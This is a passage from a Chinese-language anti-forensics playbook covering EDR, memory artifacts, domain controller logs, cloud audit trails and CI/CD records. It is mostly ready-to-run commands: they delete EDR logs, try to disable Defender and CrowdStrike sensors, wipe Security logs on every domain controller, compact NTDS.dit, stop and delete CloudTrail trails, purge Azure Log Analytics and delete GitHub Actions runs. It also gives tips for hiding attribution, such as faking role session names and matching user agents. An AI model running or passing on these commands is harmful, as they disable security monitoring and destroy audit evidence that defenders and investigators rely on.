- 代理链（`proxies=`）走 CONNECT 时，代理侧记录的是**代理自己的** TLS 指纹（若代理做 TLS 终结），你的伪装在代理之后失效。

**可恢复性**
- 历史 JA3/JA4 记录 → **不可恢复**（已在服务端/WAF/CDN 的日志里，客户端改不了历史）。
- 本机的 `curl_cffi` 安装痕迹（`site-packages`、`pip` 的 `RECORD`、`__pycache__`）→ **常规取证可恢复**（`pip list`、`strings *.pyc`）。
- 脚本源码（含 `impersonate="chrome124"`）→ **常规取证可恢复**（unallocated / `$UsnJrnl` / 编辑器 swap 文件 `.swp`）。
- 若用容器跑（`docker run --rm`）→ **需专门工具**（overlay2 的 lowerdir 层仍在 `/var/lib/docker`；`docker history` 里有镜像层）。

---

## 25. 出网 IP 暴露面：CDN 回源、邮件头、证书透明度

### 25.1 CDN 回源 IP 是从哪漏的

```bash
# ① 正常解析链：CNAME 到 CDN，A 记录是 CDN 的 anycast
dig +short target.example A
dig +short target.example CNAME
dig +short target.example NS
# ② 历史 DNS（换过 CDN 之前的直连 A 记录仍被第三方存档）
#    SecurityTrails / DNSDumpster / ViewDNS 的 historical A 记录，本机 curl 即可
curl -s "https://crt.sh/?q=%25.target.example&output=json" | python3 -m json.tool | head -40
# ③ 证书 SAN 里常带内网/源站主机名
echo | openssl s_client -connect target.example:443 -servername target.example 2>/dev/null \
  | openssl x509 -noout -text | grep -A2 'Subject Alternative Name'
# ④ 直接打源站验证（拿到 IP 后用 Host 头绕过 vhost）
curl -sk --resolve target.example:443:1.2.3.4 https://target.example/ -o /dev/null -w '%{http_code}\n'
# ⑤ 反向：从 IP 段反查归属（自建机房 vs 云厂商）
whois -h whois.cymru.com " -v 1.2.3.4"
dig +short -x 1.2.3.4
```

### 25.2 邮件头的 `Received` 链

```bash
# 一封邮件的头，从下往上读 = 从发件人到收件人的完整路径
# 最上面那条 Received 的 from/by 是最后一跳；最下面那条的 [IP] 是发信源站
grep -i '^Received:' mail.eml
# 典型形态
# Received: from mail.relay.example (mail.relay.example [203.0.113.9])
#     by mx.target.example with ESMTPS id x1y2z3 for <a@target.example>; ...
# Received: from [10.0.0.5] (unknown [198.51.100.7]) by mail.relay.example; ...
# 同批可疑头（每一条都是暴露面）
grep -iE '^(Received|Return-Path|Authentication-Results|X-Originating-IP|X-Mailer|Message-ID|X-Sender-IP):' mail.eml
# 快速提取全部 IP
grep -oiE '\[?[0-9]{1,3}(\.[0-9]{1,3}){3}\]?' mail.eml | sort -u
```

顺序规则：**头部越靠上越接近收件人**。伪造 `Received` 只能加在顶部（收件方会用自己的 SMTP 会话再插一条在最上面），所以顶部那条一定是真实的 `from <你的出口 IP>`；中部的 `Received` 才留了伪造空间，而伪造痕迹（缺 `by` 的时间、时区不自洽）取证方一条一条对。

### 25.3 证书透明度（CT）日志

```bash
# 任何公共 CA 签发的证书都会在签发后几分钟内进入 CT 日志，永久、公开、镜像多份
curl -s "https://crt.sh/?q=%25.target.example&output=json" \
  | python3 -c "import sys,json;[print(e['not_before'],e['name_value'].replace(chr(10),' | '),e['issuer_name'][:60]) for e in json.load(sys.stdin)]" | head -30
# 只查子域
curl -s "https://crt.sh/?q=%25.internal.target.example&output=json" | head -c 2000
# 其他镜像（同一份数据、不同保留策略）
curl -s "https://api.certspotter.com/v1/issuances?domain=target.example&include_subdomains=true&expand=dns_names" | head -c 2000
```

CT 的工程含义：**域名枚举的免费情报源**。一条 `<random>.target.example` 的证书能证明"有人在这个域上签过证书"，时间戳精确到分钟。这条链在客户端侧干预不到，只能在服务端避免签发（用私有 CA / 自签 / 只签 `*.` 通配）——而私有 CA 的证书在浏览器侧会告警。

**影响范围**：真正出网的源站 IP、跳板链路的每一跳 IP、TLS 证书把域名与组织绑定、CT 把"何时签了哪个域"永久公开。
**副作用**
- `--resolve` 直连源站验证 → 源站的 WAF/日志会记录一个"Host 头正确但 TLS SNI 与 IP 不匹配"的请求，这是源站侧的异常信号。
- `crt.sh` 这类 CT 查询接口有限流（429），批量枚举会触发；查询本身在目标域无痕（CT 不走目标服务器），但在查询方出口 IP 侧有 DNS/TLS 记录。
- 用自签/私有 CA 回避 CT → 浏览器直接告警，`curl -k` 能过但业务链路会挂。
- 邮件头伪造导致 SPF/DKIM 失败 → `Authentication-Results: spf=fail`，收件方网关拒信或标垃圾，且这条失败记录留在收件方。

**可恢复性**
- CDN 回源 IP 暴露 → **不可恢复**（历史 DNS 记录已被第三方存档；源站只能改成"仅允许 CDN 段回源"来减少**未来**暴露）。
- 邮件头 `Received` 链 → **不可恢复**（收件方服务器 + 归档 + 网关日志三份，都在你够不到的一侧）。
- CT 日志 → **不可恢复**（公开不可删；crt.sh/certspotter/Google Argon 各自镜像，任何一处删除都不影响其余）。
- 本机的 `dig`/`curl` 查询痕迹 → **常规取证可恢复**（`systemd-resolved` 的 `resolvectl statistics`、浏览器 DNS 缓存、`/var/log/syslog` 的 `dnsmasq` 行）。
- 源站 IP 若只出现在一次性的 `curl --resolve` 中 → **需专门工具**（本机只留 bash history 与 DNS 缓存，两者都在 §16/§23 的清理范围内）。

---

# 五、企业级取证对抗

## 26. EDR 的取证能力边界：哪些数据在云端删不掉

先把"本地"和"云端"切开。EDR 的采集器在本机，**存储与分析在云端**，本地能删的只有缓存和队列，历史早已上传。

| 平台 | 云端数据面 | 保留期（默认/可配） | 本地残留 |
|---|---|---|---|
| CrowdStrike Falcon | `Event Search`（`ProcessRollup2`/`NetworkConnectIP4`/`ImageLoad`/`DnsQuery`） | 90 天起，可加购 | `C:\Windows\System32\drivers\CrowdStrike\`、`C:\ProgramData\CrowdStrike\`（小） |
| Microsoft Defender for Endpoint | `Advanced Hunting` 的 `DeviceProcessEvents`/`DeviceNetworkEvents`/`DeviceFileEvents`/`DeviceRegistryEvents` | 30 天 | `C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Cyber\`、`.pcapng` 遥测缓存 |
| SentinelOne | `Deep Visibility`（`Process Creation`/`DNS`/`Network`） | 14–90 天 | `C:\ProgramData\SentinelOne\Logs\`、`state.db` |
| Cortex XDR | `Causality` 视图、`XQL` 查询 | 30 天起 | `C:\Program Files\Palo Alto Networks\Traps\`、`logs\` |
| Elastic / Velociraptor | 取决于自建集群 | 自定 | 本机 `logs`、`data` 目录 |

```powershell
# ① 先确认装了哪家、服务名、驱动、当前状态（别对着不存在的 EDR 做无用功）
Get-Service | Where-Object { $_.Name -match 'CrowdStrike|CSAgent|Sense|WinDefend|SentinelOne|SentinelAgent|Traps|CbDefense|mdm' } |
  Select Name,DisplayName,Status,StartType
fltmc filters
Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct | Select displayName,productState
driverquery /v | Select-String -Pattern 'csagent|csdevice|csboot|WdFilter|Sentinel|edr'

# ② 本机侧"能删的部分"（缓存/队列/日志，云端已有副本）
Remove-Item "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Cyber\*" -Recurse -Force -ErrorAction SilentlyContinue
Remove-Item "C:\ProgramData\SentinelOne\Logs\*" -Recurse -Force -ErrorAction SilentlyContinue
Remove-Item "$env:LOCALAPPDATA\Temp\*MpCmdRun*" -Force -ErrorAction SilentlyContinue
Remove-Item "C:\Windows\Temp\MpCmdRun.log" -Force -ErrorAction SilentlyContinue

# ③ 让 sensor 停止上报（能否停，取决于 tamper protection）
Set-MpPreference -DisableRealtimeMonitoring $true    # MDE：tamper protection 开启时直接报错
Stop-Service WinDefend -Force                        # 默认返回 Access denied（PPL 保护）
sc.exe stop csagent                                  # Falcon：受保护，拒绝
sc.exe config csagent start= disabled                # 同上，改不动
fltmc unload WdFilter                                # 需要内核权限，被保护时失败
net stop Sense                                       # Sense 服务被 PPL 保护
```

工程事实（这几条决定"能否靠本地动作切断云端记录"）：

1. **sensor 的上报队列在内存 + 加密本地缓存**，队列里未发出的数据在 `stop` 时不会发，但**已发出的不可撤回**。
2. **MDE 的卸载包（offboarding package）只能从云端门户下载**，本地没有包时 `MpCmdRun.exe -RemoveDefinitions` 之类只能清特征库，sensor 本体卸不掉。
3. **Falcon 的 sensor 卸载需要 `Customer ID` + 卸载令牌**（`-uninstall` 带 token），没有 token 只能靠 `Reveal`/`recovery` 流程。
4. **ETW 的 `Microsoft-Windows-Threat-Intelligence` provider 只有 PPL 进程能订阅**，所以"自己写个 collector 代替 EDR"这条路对普通管理员关闭。
5. **EDR 自己做取证采集**（`CrowdStrike RTR`、MDE 的 `Live Response`、`Investigate` 包），触发后会把内存、`MFT`、注册表 hive 直接拉到云端 —— 这比本地日志更完整。

**影响范围**：本机的实时告警队列、缓存、日志；**不影响**云端已入库的进程树/网络/模块加载记录。
**副作用**
- `Set-MpPreference -DisableRealtimeMonitoring $true` 在 tamper protection 下失败，失败动作进 `Microsoft-Windows-Windows Defender/Operational`（5007 配置变更事件），比不做更醒目。
- `sc config ... start= disabled` 改了注册表 `Start` 值，`Get-Service` 的 `StartType` 变化是持久可见的改动。
- `fltmc unload` 失败会留下 `Filter unload failed` 的内核日志。
- 强行终止 sensor 进程 → 云端出现"agent 离线"告警（`CrowdStrike` 的 `Sensor Offline`、MDE 的 `Device not reporting`），这类告警在 SOC 里的优先级高于单条检测。

**可恢复性**
- 本地日志/缓存删除 → **不可恢复（本机）**：这些数据的权威副本在云端，本地删掉不减少任何云端记录，反而触发"agent 掉线"检测。
- 云端 `Event Search` / `Advanced Hunting` 记录 → **不可恢复**（租户 API 才能查，且删除动作本身进云端 audit log）。
- EDR 的离线缓存（`state.db`、加密队列文件）→ **需专门工具**（AES 密钥在驱动里，Volatility3 的 `windows.memmap` + 密钥搜索）。
- 设备从门户 `offboard` → 本机 sensor 停止上报，但云端保留历史与 `offboard` 动作记录 → **不可恢复**。

---

## 27. 内存取证对抗：`pagefile.sys`、`hiberfil.sys`、崩溃转储

内存侧证据的载体只有四个文件 + 一个活体：

| 载体 | 路径 | 内容 | 清理动作 |
|---|---|---|---|
| 页文件 | `C:\pagefile.sys`（可多个卷） | 被换出的进程页，含明文凭据、密钥、命令输出 | 关机清页文件 / 删页文件 |
| 休眠文件 | `C:\hiberfil.sys` | **完整物理内存快照**（含 BitLocker VMK 明文） | `powercfg -h off` |
| 崩溃转储 | `C:\Windows\MEMORY.DMP`、`C:\Windows\Minidump\*.dmp` | 内核+部分用户态 | 关闭 + 删除 |
| WER 转储 | `%LOCALAPPDATA%\CrashDumps\*.dmp` | 单进程完整内存 | 关闭 WER + 删除 |
| 活体内存 | 物理 RAM | 一切 | 断电 |

```powershell
# ===== 页文件 =====
# ① 关机时清零（一劳永逸，代价是关机变慢；注册表项本身是 IOC）
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v ClearPageFileAtShutdown /t REG_DWORD /d 1 /f
# ② 直接删掉页文件（= 关闭虚拟内存，不再产生新残留）
wmic pagefileset where name="C:\\pagefile.sys" delete
# 或注册表方式
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v PagingFiles /t REG_MULTI_SZ /d "" /f
# ③ 确认当前页文件位置与大小（多个卷各有一份）
wmic pagefile list /format:list
Get-CimInstance Win32_PageFileUsage | Select Name,AllocatedBaseSize,CurrentUsage

# ===== 休眠文件 =====
powercfg -h off                       # 关休眠 + 关快速启动，hiberfil.sys 立即被删
powercfg /hibernate off               # 同义（老语法）
Get-ChildItem C:\hiberfil.sys -Force -ErrorAction SilentlyContinue
# 只想缩小不想全关（保留快速启动）
powercfg -h -size 0                   # Win10+ 支持，文件从 GB 级降到 0
powercfg -a                           # 确认 "Hibernate" 已不可用

# ===== 崩溃转储 =====
reg add "HKLM\SYSTEM\CurrentControlSet\Control\CrashControl" /v CrashDumpEnabled /t REG_DWORD /d 0 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Control\CrashControl" /v AutoReboot /t REG_DWORD /d 0 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Control\CrashControl" /v AlwaysKeepMemoryDump /t REG_DWORD /d 0 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Control\CrashControl" /v DumpFile /t REG_EXPAND_SZ /d "C:\\Windows\\MEMORY.DMP" /f
Remove-Item C:\Windows\MEMORY.DMP -Force -ErrorAction SilentlyContinue
Remove-Item C:\Windows\Minidump\*.dmp -Force -ErrorAction SilentlyContinue
Remove-Item C:\Windows\LiveKernelReports\*.dmp -Recurse -Force -ErrorAction SilentlyContinue

# ===== WER / 应用转储 =====
reg add "HKLM\SOFTWARE\Microsoft\Windows\Windows Error Reporting" /v Disabled /t REG_DWORD /d 1 /f
reg add "HKLM\SOFTWARE\Microsoft\Windows\Windows Error Reporting" /v DontSendAdditionalData /t REG_DWORD /d 1 /f
reg add "HKLM\SOFTWARE\Microsoft\Windows\Windows Error Reporting\LocalDumps" /v DumpType /t REG_DWORD /d 0 /f
Remove-Item "$env:LOCALAPPDATA\CrashDumps\*.dmp" -Force -ErrorAction SilentlyContinue
Remove-Item "$env:PROGRAMDATA\Microsoft\Windows\WER\*" -Recurse -Force -ErrorAction SilentlyContinue
Disable-WindowsErrorReporting -ErrorAction SilentlyContinue

# ===== 让内存尽快掉电（最后一步） =====
# 冷启动攻击窗口：断电后 DRAM 内容在数秒到数分钟内衰减，低温可延长
shutdown /s /t 0 /f
# 关键：先 powercfg -h off 再关机，否则 hiberfil 里躺着上一次的内存快照
```

一个必须知道的联动：**BitLocker 的 VMK 在内存里是明文**，`hiberfil.sys` 是完整内存镜像 → 一份 hiberfil 等于把全盘加密解开。`powercfg -h off` 不只是反取证，它同时是"拿走 hiberfil 就等于拿走密钥"这条链的切断点。

**影响范围**：已换出的进程页（凭据、`lsass` 残留、命令行、解密后的文件内容）、完整内存快照、蓝屏现场、应用崩溃现场。
**副作用**
- `ClearPageFileAtShutdown=1` → 关机时间显著变长（大页文件上数十秒），且这个注册表项是公开的反取证指标。
- 关闭页文件 → 大内存压力的应用（SQL Server、浏览器多标签、编译）直接 OOM 崩溃（可感知）；`Get-CimInstance Win32_PageFileUsage` 变空。
- `powercfg -h off` → 快速启动同时关闭，开机变慢；`hiberfil.sys` 从 GB 级消失，卷的可用空间突增（`fsutil volume diskfree` 可见）。
- `CrashDumpEnabled=0` → 之后真实蓝屏不再产生 dump，运维定位不了故障（业务代价）。
- `WER Disabled=1` → 所有应用的崩溃上报停止，`Microsoft-Windows-Windows Error Reporting` 日志断流。
- 删 `MEMORY.DMP` 不改 `CrashControl` → 下次蓝屏又生成一份，等于白删。

**可恢复性**
- `ClearPageFileAtShutdown=1` 后正常关机 → **不可恢复**（页文件被 0 覆写）。
- 删页文件（未覆写）→ **需专门工具**：NTFS 上被删的 `pagefile.sys` 是大段连续簇，`bulk_extractor`/`photorec` 能 carve 出 `MZ`/明文凭据；`$MFT` 里残留文件名与大小。
- `hiberfil.sys` 被 `powercfg -h off` 删除 → **需专门工具**：文件头是 `hibr`/`wake` 签名 + 固定 `PO_MEMORY_IMAGE` 结构，unallocated 里可 carve；文件大小 = 内存大小，覆盖概率取决于后续写入量，短期内多数簇完好。
- `MEMORY.DMP` / `Minidump` 删除 → **需专门工具**（`PAGEDU64` 签名 carve）。
- 活体内存取证（`winpmem`、`DumpIt`、`Magnet RAM Capture`、`LiveKD`）→ **不可恢复**，只能靠断电缩短窗口；`LiveKD` 只需要 `SeDebugPrivilege`，管理员随时可抓，这一层在主机内阻断不了。
- 已被 Volatility3 解析过的内存（`windows.pslist`/`windows.hashdump`/`windows.cmdline`）→ **不可恢复**（离线副本已在分析方手里）。

---

## 28. 域控侧痕迹：4662/5136 的本地可清与 SIEM 不可清

域控上发生的每一次目录写入，落点有三处，只有第一处在本机：

| 落点 | 存储 | 本机可删 | 保留期 |
|---|---|---|---|
| DC 的 `Security.evtx` | `C:\Windows\System32\winevt\Logs\Security.evtx` | 可（留 1102） | 按 `MaxSize` 覆盖写 |
| WEF / SIEM collector | 收集端 `ForwardedEvents.evtx` 或 SIEM 存储 | 不可 | 90 天起 |
| `NTDS.dit` 的复制元数据 + tombstone | DC 自己的 `%SystemRoot%\NTDS\ntds.dit` | 部分（需离线） | tombstone 180 天 |

### 28.1 关键事件与它记在哪

| EventID | 含义 | 触发条件 | 关键字段 |
|---|---|---|---|
| 4662 | 对 AD 对象的操作 | 对象/属性上配了 SACL（**默认不开**，多数环境靠 5136 或 4662 + `Directory Service Access` 审核） | `ObjectName`、`Properties`（属性 GUID）、`AccessMask` |
| 5136 | 目录服务对象被修改 | 默认开启 `Directory Service Changes` 审核 | `DSName`、`AttributeLDAPDisplayName`、`AttributeValue`（旧值/新值） |
| 5137 / 5138 / 5139 | 对象创建 / 反删除 / 移动 | 同上 | `ObjectDN`、`NewObjectDN` |
| 5141 | 对象删除 | 同上 | `ObjectDN`、`TreeDelete` |
| 4720 / 4722 / 4724 / 4728 / 4732 / 4756 | 账号创建 / 启用 / 改密 / 加组 | 默认审核 | `TargetUserName`、`SubjectUserName` |
| 4768 / 4769 / 4771 | Kerberos TGT / TGS / 预认证失败 | 默认审核 | `TargetUserName`、`ServiceName`、`TicketOptions`、`TicketEncryptionType`（RC4=`0x17` 是 Kerberoast 的指纹） |
| 4776 | NTLM 认证 | 默认审核 | `TargetUserName`、`Workstation` |
| 4624 type 3 / 10 | 网络 / 远程交互登录 | 默认审核 | `IpAddress`、`LogonProcess`、`AuthenticationPackage` |
| 4928 / 4932 | 命名上下文建立 / 复制同步开始 | 复制发生时 | `NCName`、`SourceDRA`、`DestinationDRA` |
| 1102 | 安全日志被清空 | `wevtutil cl Security` | `SubjectUserName`、`SubjectLogonId` |

```powershell
# 先看审核策略开没开（决定了有没有 5136 可清）
auditpol /get /category:* | Select-String 'Directory Service|Account Management|Logon'
auditpol /get /subcategory:"Directory Service Changes"
# 拉取目录写入事件
Get-WinEvent -FilterHashtable @{LogName='Security';Id=5136,5137,5138,5139,5141} -MaxEvents 50 |
  Select TimeCreated,Id,@{n='DN';e={$_.Properties[0].Value}},@{n='Attr';e={$_.Properties[4].Value}} | ft -Auto
# 查某个对象的属性级历史（这条最狠：每个属性的每次变更都有旧值）
Get-WinEvent -FilterHashtable @{LogName='Security';Id=5136} |
  Where-Object { $_.Message -match 'CN=svc_backup' } | Select -First 20 | Format-List TimeCreated,Message
```

### 28.2 本地清洗（把 DC 的 `Security.evtx` 当普通文件处理）

```powershell
# ① 只删窗口内的记录：先导出、过滤、再重建卷（不是 truncate，是换文件）
wevtutil epl Security C:\Windows\Temp\Sec.evtx
# 用 EvtxECmd / python-evtx 过滤掉目标 EventRecordID 段后重建成新 evtx，再替换
# 工程现实：evtx 的 chunk 结构（64KB/块）导致"删中间几条"必然重排 chunk header，
#           EventRecordID 出现空洞 → 比不清更醒目。所以要么整卷清，要么不动。

# ② 整卷清（留 1102，但 1102 里的 SubjectLogonId 会指向一次真实登录）
wevtutil cl Security
wevtutil cl "Microsoft-Windows-Directory-Services-SAM/Audit"
wevtutil cl "Microsoft-Windows-Kerberos-Key-Distribution-Center/Operational"
wevtutil cl "DFS Replication"

# ③ 只针对某台 DC（多 DC 环境里逐台做，注意复制会互相覆盖审计？不会，审计是本地的）
$dcs = (Get-ADDomainController -Filter *).Name
Invoke-Command -ComputerName $dcs -ScriptBlock { wevtutil cl Security }

# ④ NTDS.dit 侧：被删对象的 tombstone 只能靠压实清掉（离线、需停机）
# 先看 tombstone 生命周期
Get-ADObject "CN=Directory Service,CN=Windows NT,CN=Services,$((Get-ADRootDSE).ConfigurationNamingContext)" `
  -Properties tombstoneLifetime,msDS-DeletedObjectLifetime
# 离线压实（必须停 AD DS，且必须先备份）
ntdsutil "activate instance ntds" "files" "compact to C:\Temp" q q
# 压实后：已过 tombstone 生命周期的对象从 ntds.dit 物理消失，链接表重排
# 代价：DC 停机 + 复制中断 + 压实后的 ntds.dit 大小变化是最直接的时间点证据
```

`AD Recycle Bin` 开启后的差异：开启时被删对象进 `CN=Deleted Objects` 且**保留全部属性**（`isDeleted=TRUE`、`lastKnownParent`、`msDS-LastKnownRDN`），`msDS-DeletedObjectLifetime` 默认 180 天；未开启时是普通 tombstone（只留少部分属性）。清场时必须区分这两种状态。

```powershell
# 看回收站里躺着什么（= 你删掉的对象的完整副本）
Get-ADObject -Filter 'isDeleted -eq $true -IncludeDeletedObjects' -IncludeDeletedObjects `
  -Properties lastKnownParent,whenCreated,whenChanged,msDS-LastKnownRDN |
  Select Name,lastKnownParent,whenCreated,whenChanged | ft -Auto
# 恢复一个（确认它还在）
Restore-ADObject -Identity "<GUID>"
```

### 28.3 复制元数据：`repadmin` 里那份改不掉的东西

```powershell
# 每个对象的属性级版本号（USN）与来源 DC、时间
repadmin /showobjmeta DC01 "CN=svc_backup,CN=Users,DC=corp,DC=local"
# 输出：Attribute / Originating DC / Version / Last Originating Change Time
# 关键点：Added/Modified 的时间戳是「源 DC 的本地时间」，且 Version 号单调递增
#         改 whenCreated 不会改 Version，也不会改 Last Originating Change Time 序列
repadmin /showrepl                          # 复制拓扑与最近成功时间
repadmin /showutdvec DC01 "DC=corp,DC=local"  # 每台 DC 的最高 USN（= 复制水位）
repadmin /queue                             # 待复制队列
repadmin /showbackup                        # 备份的 USN 水位

# 复制元数据只读不可改；唯一能"降低可见度"的动作是不触发新的复制
# 但任何写入都会广播到全部 DC —— 这就是「本地删不掉」的物理原因
```

**影响范围**：谁在什么时候改了哪个对象的哪个属性、从哪台机器登录、用了什么认证包；`ntds.dit` 里每个属性的 `Version`/`OriginatingChangeTime`/`OriginatingDSA` 三元组；tombstone 与回收站里的完整副本。
**副作用**
- `wevtutil cl Security` 在 DC 上 → 1102 立即被 WEF 转发，**域内每台 DC 的 1102 是 P1 级告警**；同时 `Repadmin`/`dcdiag` 的日志出现"安全日志被清空"的运维事件。
- 5136 被清 → 但 4662 若同时开着，`Properties` 里的属性 GUID 仍描述同一批操作；两卷都清才闭环，而两卷各留一条 1102。
- `ntdsutil files compact` 需要停 `NTDS` 服务 → 域内认证中断、`dcdiag` 报错、业务系统全部掉线（可感知的强信号），且 `ntds.dit` 的 `$SI` 时间与大小变化永久可见。
- 压实后 `ntds.dit` 的 `dSA` 签名不变，但 `repadmin /showutdvec` 的 USN 水位会跳（记录在其它 DC 的 `repsFrom` 里）。
- 删回收站对象（`Remove-ADObject -IncludeDeletedObjects`）会再产生一条 5136/5141 —— 清理动作本身是新的审计事件。

**可恢复性**
- DC 的 `Security.evtx` 被清 → **需专门工具**（本地）：`.evtx` 的 64KB chunk 在 unallocated 里可 carve（`EvtxECmd`、`bulk_extractor` 的 `ElfFile\0` 签名）；`$UsnJrnl` 有 `.evtx` 的大小变化记录。
- WEF collector / SIEM → **不可恢复**（本机够不到；collector 侧还有 `ForwardedEvents.evtx` 的独立副本）。
- `ntds.dit` 里已压实的对象 → **不可恢复**（物理删除 + 链接表重排；只有备份/`IFM` 介质里还有）。
- tombstone 未过期（180 天内）→ **常规取证可恢复**（`Get-ADObject -IncludeDeletedObjects`、`ldp.exe` 打开 `CN=Deleted Objects`、`ntdsxtract` 离线解析）。
- 复制元数据（`Version`/`OriginatingChangeTime`）→ **需专门工具**：`ntds.dit` 的 `msDS-ReplAttributeMetaData` 是构造属性，离线解析 `dissect.esedb`/`ntdsxtract` 可读；`repadmin /showobjmeta` 实时可查。
- `whenCreated` 被篡改 → **常规取证可恢复**：`objectSid` 的 RID 是单调递增分配的，`whenCreated` 造假与 RID 序矛盾（新伪造的老时间 + 高 RID = 一眼假）。

---

## 29. 云审计日志：CloudTrail / Azure Activity 只能减少产生

云侧的规则和主机侧相反：**审计日志的删除动作本身是审计事件**，所以工程目标不是"删"，是"让事件不发生"。

| 云 | 日志 | 默认保留 | 能否关 | 关闭/删除本身留什么 |
|---|---|---|---|---|
| AWS | CloudTrail `Event history`（管理事件） | 90 天（控制台，不可删） | 关不掉 | — |
| AWS | CloudTrail trail → S3 | 自定（可开 Object Lock / WORM） | `stop-logging` | `StopLogging`、`DeleteTrail` 事件 |
| AWS | CloudTrail `Data events`（S3 `GetObject`、Lambda `Invoke`） | 默认**不记录** | 需显式开启 | 开启动作 `PutEventSelectors` |
| AWS | GuardDuty / Security Hub | 90 天 | 可 `Disable` | `DisableGuardDuty` 事件 |
| Azure | `Activity Log`（控制面） | 90 天 | 关不掉 | — |
| Azure | `Diagnostic settings` → Log Analytics / Storage | 自定（30 天起） | 可删 | `Microsoft.Insights/diagnosticSettings/delete` |
| Azure | Entra ID `Sign-in logs` / `Audit logs` | 30 天（P1/P2 可延） | 关不掉 | — |
| GCP | `Admin Activity` audit logs | **400 天，不可关不可删** | 关不掉 | — |
| GCP | `Data Access` logs | 默认关闭 | 可关 | `SetIamPolicy` 事件 |

```bash
# ===== AWS =====
aws cloudtrail describe-trails --include-shadow-trails
aws cloudtrail get-trail-status --name org-trail
aws cloudtrail lookup-events --lookup-attributes AttributeKey=EventName,AttributeValue=ConsoleLogin --max-items 20
aws cloudtrail lookup-events --start-time 2026-11-15T00:00:00Z --end-time 2026-11-16T23:59:59Z \
  --query 'Events[].{T:EventTime,N:EventName,U:Username}' --output table
# 关日志（会产生 StopLogging 事件，且 CloudTrail 的 Event history 仍记这条）
aws cloudtrail stop-logging --name org-trail
aws cloudtrail delete-trail --name org-trail
# 看 S3 里的 trail 是否开了 Object Lock（开了就删不掉，只能等保留期）
aws s3api get-object-lock-configuration --bucket my-trail-bucket
aws s3api get-bucket-versioning --bucket my-trail-bucket
# 减少事件产生的唯一有效面：控制面少动，走数据面
# S3 GetObject 默认不进 management event；开了 data event 才被记
aws cloudtrail get-event-selectors --trail-name org-trail

# ===== Azure =====
az monitor activity-log list --max-events 20 --query '[].{T:eventTimestamp,O:operationName.value,C:caller}'
az monitor diagnostic-settings list --resource /subscriptions/<sub>
az monitor diagnostic-settings delete --name send-to-la --resource /subscriptions/<sub>
az monitor log-analytics workspace table list --workspace-name <ws> -g <rg>
# Log Analytics 的 Purge（需 Purge 权限，且 Purge 动作本身记录在 _LogOperation 表）
az monitor log-analytics workspace purge --workspace-name <ws> -g <rg> \
  --table SecurityEvent --columns TimeGenerated --start-time 2026-11-16T00:00:00Z --end-time 2026-11-16T01:00:00Z

# ===== GCP =====
gcloud logging read 'logName:"cloudaudit.googleapis.com"' --limit 20 --format json
gcloud logging sinks list
gcloud logging sinks delete <sink>          # 只是不再导出，Admin Activity 仍在
gcloud projects get-iam-policy <proj> --format json | head -40
```

工程事实（决定"能否少留痕"）：

1. **控制面（management event）默认全记，关不掉**。`CreateUser`、`AttachRolePolicy`、`RunInstances`、`AuthorizeSecurityGroupIngress` 一条不落。
2. **数据面（data event）默认不记**。S3 的 `GetObject`/`PutObject`、DynamoDB 的 `GetItem`、SQS 的 `SendMessage`、Lambda 的 `Invoke` 都要显式开启 —— 这是唯一"用得多但不留痕"的面。
3. **身份即证据**：`userIdentity` 里的 `accessKeyId`、`sessionContext`（角色会话）、`sourceIPAddress`、`userAgent` 全部落库。用已有角色的临时凭据干活，`userIdentity.type=AssumedRole`，溯源到角色而不是人；但 `roleSessionName` 是调用方自己填的，这一格能填成"运维脚本"。
4. **`userAgent` 是强指纹**：`aws-cli/2.x Python/3.x` 与 `Boto3/1.x` 与 `console.amazonaws.com` 区分得清清楚楚。要混进正常流量就用控制台或业务系统自己的 SDK 版本。
5. **`eventTime` 是服务端时间**，客户端时钟改不了它。

**影响范围**：云上每一次 API 调用（谁、从哪个 IP、用什么凭据、改了什么资源）、资源变更前后状态（`requestParameters`/`responseElements`）。
**副作用**
- `stop-logging` 后新事件不再进 trail，但 90 天 `Event history` 里 `StopLogging` 与 `DeleteTrail` 明晃晃；SOC 对这两条有专门规则。
- 删 `diagnostic settings` → Azure 侧 `Microsoft.Insights/diagnosticSettings/delete` 事件进 Activity Log，且 Log Analytics 里之前的数据不动。
- `Purge` Log Analytics → 需要 `Microsoft.OperationalInsights/workspaces/purge/action` 权限，动作写进 `_LogOperation` 表（"谁在何时 purge 了哪张表哪个时间窗"）。
- 关 `GuardDuty`/`Defender for Cloud` → `DisableGuardDuty`/`DeletePricing` 事件 + 邮件通知订阅者（很多环境配了"安全服务被关闭"的告警）。
- 用 root/全局管理员凭据做这些动作 → `userIdentity.type=Root`，这是最高优先级告警。

**可恢复性**
- CloudTrail `Event history`（90 天）→ **不可恢复**（服务端保留，控制台与 API 都删不掉）。
- S3 上的 trail 日志（开了 Object Lock）→ **不可恢复**（WORM，保留期内连 root 都删不掉；`s3:DeleteObject` 直接 `AccessDenied`）。
- Azure Activity Log 90 天 → **不可恢复**；Log Analytics 未 purge 的部分 → **不可恢复**；已 purge 的时间窗 → **需专门工具**（Storage 账户里的 `InsightsActivityLogs` 容器若还开着导出，副本仍在）。
- GCP `Admin Activity` 400 天 → **不可恢复**。
- 本机的 `aws`/`az`/`gcloud` CLI 凭据与历史（`~/.aws/credentials`、`~/.azure/`、`~/.config/gcloud/`、`~/.bash_history`）→ **常规取证可恢复**。

---

## 30. 供应链侧：CI/CD 日志与制品仓库记录

```bash
# ===== GitHub Actions =====
gh run list --limit 20
gh run view <run-id> --log                # job 级日志（保留 90 天，公开库 90 天 / 私有库可配）
gh run delete <run-id>                    # 删 run（日志一并消失，但 audit log 有记录）
gh api /repos/<owner>/<repo>/actions/runs/<id>/artifacts
gh api -X DELETE /repos/<owner>/<repo>/actions/artifacts/<artifact-id>
gh api /orgs/<org>/audit-log --paginate | jq '.[] | select(.action|test("workflow|secret|member"))'
# 关键：删 run 不删 audit log 里的 workflows.deleted_workflow_run / workflow_run.deleted

# ===== GitLab CI =====
# 项目设置里的 "Delete pipelines" 需要 Maintainer+；job log 保留由 ci_delete_pipelines_in_seconds 控制
curl -s --header "PRIVATE-TOKEN: $T" "https://gitlab/api/v4/projects/<id>/pipelines" | head -c 2000
